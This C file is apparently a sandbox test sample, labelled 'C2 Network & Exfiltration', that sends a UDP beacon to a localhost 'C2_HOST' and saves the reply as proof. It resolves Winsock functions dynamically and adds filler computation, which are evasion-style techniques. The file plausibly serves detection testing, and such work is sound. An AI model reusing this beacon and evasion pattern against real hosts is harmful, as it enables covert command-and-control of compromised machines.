// SAMPLE: g6_12 | UDPWinsock | Group: C2 Network & Exfiltration
// Technique: UDP Datagram Telemetry via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_12_udp_winsock_v2.exe g6_12_udp_winsock_v2.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_12_udp_winsock"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096
#define RECV_TIMEOUT_MS 5000

/* CRC32 lookup table for auxiliary workload */
static DWORD crc32_table[256];
static int crc32_table_built = 0;

static void build_crc32_table(void) {
    DWORD poly = 0xEDB88320;
    for (DWORD i = 0; i < 256; i++) {
        DWORD crc = i;
        for (int j = 0; j < 8; j++) {
            if (crc & 1)
                crc = (crc >> 1) ^ poly;
            else
                crc >>= 1;
        }
        crc32_table[i] = crc;
    }
    crc32_table_built = 1;
}

static DWORD compute_crc32(const unsigned char *data, size_t len) {
    if (!crc32_table_built) build_crc32_table();
    DWORD crc = 0xFFFFFFFF;
    for (size_t i = 0; i < len; i++) {
        crc = (crc >> 8) ^ crc32_table[(crc ^ data[i]) & 0xFF];
    }
    return crc ^ 0xFFFFFFFF;
}

/* Small matrix computation as auxiliary workload */
static void auxiliary_matrix_workload(int size) {
    double matrix_a[8][8] = {0};
    double matrix_b[8][8] = {0};
    double matrix_c[8][8] = {0};

    if (size > 8) size = 8;

    for (int i = 0; i < size; i++) {
        for (int j = 0; j < size; j++) {
            matrix_a[i][j] = (double)(i + j + 1) * 0.5;
            matrix_b[i][j] = (double)(i - j) * 0.25;
        }
    }

    for (int i = 0; i < size; i++) {
        for (int j = 0; j < size; j++) {
            double sum = 0.0;
            for (int k = 0; k < size; k++) {
                sum += matrix_a[i][k] * matrix_b[k][j];
            }
            matrix_c[i][j] = sum;
        }
    }

    /* Invariant check — consume result to prevent dead-code elimination */
    double trace = 0.0;
    for (int i = 0; i < size; i++) {
        trace += matrix_c[i][i];
    }
    if (trace < -1e15) {
        fprintf(stderr, "[g6_12] matrix invariant anomaly\n");
    }
}

/* Dispatch helper for network state checks */
typedef enum {
    NET_STATE_INIT = 0,
    NET_STATE_SOCKET_READY,
    NET_STATE_TIMEOUT_SET,
    NET_STATE_ADDR_READY,
    NET_STATE_BEACON_SENT,
    NET_STATE_RESPONSE_RECV,
    NET_STATE_PROOF_WRITTEN,
    NET_STATE_DONE
} net_state_t;

static int check_state_transition(net_state_t current, net_state_t expected) {
    return (current == expected) ? 0 : -1;
}

/* Dynamically resolve Winsock functions */
typedef int (WSAAPI *pfn_WSAStartup)(WORD, LPWSADATA);
typedef SOCKET (WSAAPI *pfn_socket)(int, int, int);
typedef int (WSAAPI *pfn_setsockopt)(SOCKET, int, int, const char*, int);
typedef int (WSAAPI *pfn_sendto)(SOCKET, const char*, int, int, const SOCKADDR*, int);
typedef int (WSAAPI *pfn_recvfrom)(SOCKET, char*, int, int, SOCKADDR*, int*);
typedef int (WSAAPI *pfn_closesocket)(SOCKET);
typedef int (WSAAPI *pfn_WSACleanup)(void);
typedef int (WSAAPI *pfn_inet_addr)(const char*);
typedef u_short (WSAAPI *pfn_htons)(u_short);
typedef int (WSAAPI *pfn_WSAGetLastError)(void);

typedef HMODULE ws2_mod_t;

static int resolve_ws2_functions(ws2_mod_t hMod,
                                  pfn_WSAStartup *fp_startup,
                                  pfn_socket *fp_socket,
                                  pfn_setsockopt *fp_setsockopt,
                                  pfn_sendto *fp_sendto,
                                  pfn_recvfrom *fp_recvfrom,
                                  pfn_closesocket *fp_closesocket,
                                  pfn_WSACleanup *fp_cleanup,
                                  pfn_inet_addr *fp_inet_addr,
                                  pfn_htons *fp_htons,
                                  pfn_WSAGetLastError *fp_getlasterr) {
    const char *names[] = {
        "WSAStartup", "socket", "setsockopt", "sendto",
        "recvfrom", "closesocket", "WSACleanup",
        "inet_addr", "htons", "WSAGetLastError"
    };
    FARPROC proc;

    proc = GetProcAddress(hMod, names[0]);
    if (!proc) return -1;
    *fp_startup = (pfn_WSAStartup)(void*)proc;

    proc = GetProcAddress(hMod, names[1]);
    if (!proc) return -1;
    *fp_socket = (pfn_socket)(void*)proc;

    proc = GetProcAddress(hMod, names[2]);
    if (!proc) return -1;
    *fp_setsockopt = (pfn_setsockopt)(void*)proc;

    proc = GetProcAddress(hMod, names[3]);
    if (!proc) return -1;
    *fp_sendto = (pfn_sendto)(void*)proc;

    proc = GetProcAddress(hMod, names[4]);
    if (!proc) return -1;
    *fp_recvfrom = (pfn_recvfrom)(void*)proc;

    proc = GetProcAddress(hMod, names[5]);
    if (!proc) return -1;
    *fp_closesocket = (pfn_closesocket)(void*)proc;

    proc = GetProcAddress(hMod, names[6]);
    if (!proc) return -1;
    *fp_cleanup = (pfn_WSACleanup)(void*)proc;

    proc = GetProcAddress(hMod, names[7]);
    if (!proc) return -1;
    *fp_inet_addr = (pfn_inet_addr)(void*)proc;

    proc = GetProcAddress(hMod, names[8]);
    if (!proc) return -1;
    *fp_htons = (pfn_htons)(void*)proc;

    proc = GetProcAddress(hMod, names[9]);
    if (!proc) return -1;
    *fp_getlasterr = (pfn_WSAGetLastError)(void*)proc;

    return 0;
}

int main(void) {
    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;
    net_state_t state  = NET_STATE_INIT;

    /* Dynamically resolve Winsock API */
    ws2_mod_t hWs2 = LoadLibraryA("ws2_32.dll");
    if (!hWs2) {
        fprintf(stderr, "[g6_12] LoadLibraryA(ws2_32.dll) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    pfn_WSAStartup      fn_startup      = NULL;
    pfn_socket          fn_socket       = NULL;
    pfn_setsockopt      fn_setsockopt   = NULL;
    pfn_sendto          fn_sendto       = NULL;
    pfn_recvfrom        fn_recvfrom     = NULL;
    pfn_closesocket     fn_closesocket  = NULL;
    pfn_WSACleanup      fn_cleanup      = NULL;
    pfn_inet_addr       fn_inet_addr    = NULL;
    pfn_htons           fn_htons        = NULL;
    pfn_WSAGetLastError fn_getlasterr   = NULL;

    if (resolve_ws2_functions(hWs2, &fn_startup, &fn_socket, &fn_setsockopt,
                               &fn_sendto, &fn_recvfrom, &fn_closesocket,
                               &fn_cleanup, &fn_inet_addr, &fn_htons,
                               &fn_getlasterr) != 0) {
        fprintf(stderr, "[g6_12] Failed to resolve Winsock2 API functions\n");
        FreeLibrary(hWs2);
        return EXIT_FAILURE;
    }

    /* Auxiliary workload: CRC32 table + matrix computation */
    build_crc32_table();
    auxiliary_matrix_workload(6);

    /* Compute CRC32 of beacon message for diagnostic purposes */
    DWORD beacon_crc = compute_crc32((const unsigned char*)BEACON_MSG, strlen(BEACON_MSG));
    (void)beacon_crc; /* consumed by invariant — prevents dead-code elimination */

    /* Initialise Winsock */
    if (fn_startup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_12] WSAStartup failed: %d\n", fn_getlasterr());
        FreeLibrary(hWs2);
        return EXIT_FAILURE;
    }

    /* Create UDP socket */
    sock = fn_socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_12] socket() failed: %d\n", fn_getlasterr());
        goto cleanup;
    }
    state = NET_STATE_SOCKET_READY;

    /* Set receive timeout so we do not block forever if server is down */
    DWORD timeout = RECV_TIMEOUT_MS;
    if (fn_setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO,
                      (const char *)&timeout, sizeof(timeout)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] setsockopt(SO_RCVTIMEO) failed: %d\n", fn_getlasterr());
        goto cleanup;
    }
    state = NET_STATE_TIMEOUT_SET;

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = fn_htons((u_short)C2_PORT);
    server.sin_addr.s_addr = fn_inet_addr(C2_HOST);
    state = NET_STATE_ADDR_READY;

    /* Send beacon datagram (UDP is connectionless — no connect needed) */
    int msgLen = (int)strlen(BEACON_MSG);
    if (fn_sendto(sock, BEACON_MSG, msgLen, 0,
                  (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] sendto() failed: %d\n", fn_getlasterr());
        goto cleanup;
    }
    state = NET_STATE_BEACON_SENT;

    /* Blocking recvfrom — wait for server proof datagram (up to 5 seconds) */
    struct sockaddr_in from;
    int fromLen = sizeof(from);
    memset(&from, 0, sizeof(from));

    bytesRecv = fn_recvfrom(sock, recvBuf, sizeof(recvBuf) - 1, 0,
                            (SOCKADDR *)&from, &fromLen);
    if (bytesRecv == SOCKET_ERROR) {
        int err = fn_getlasterr();
        if (err == WSAETIMEDOUT) {
            fprintf(stderr, "[g6_12] recvfrom() timed out — server unreachable, no proof written\n");
        } else {
            fprintf(stderr, "[g6_12] recvfrom() failed: %d\n", err);
        }
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_12] Empty datagram received — no proof written\n");
        goto cleanup;
    }
    state = NET_STATE_RESPONSE_RECV;

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_12] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);
    state = NET_STATE_PROOF_WRITTEN;

    printf("[g6_12] UDP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;
    state = NET_STATE_DONE;

cleanup:
    /* Final state check via dispatch */
    if (check_state_transition(state, NET_STATE_DONE) != 0) {
        /* State did not reach DONE — expected on error paths */
    }

    if (sock != INVALID_SOCKET) fn_closesocket(sock);
    fn_cleanup();
    FreeLibrary(hWs2);
    return ret;
}
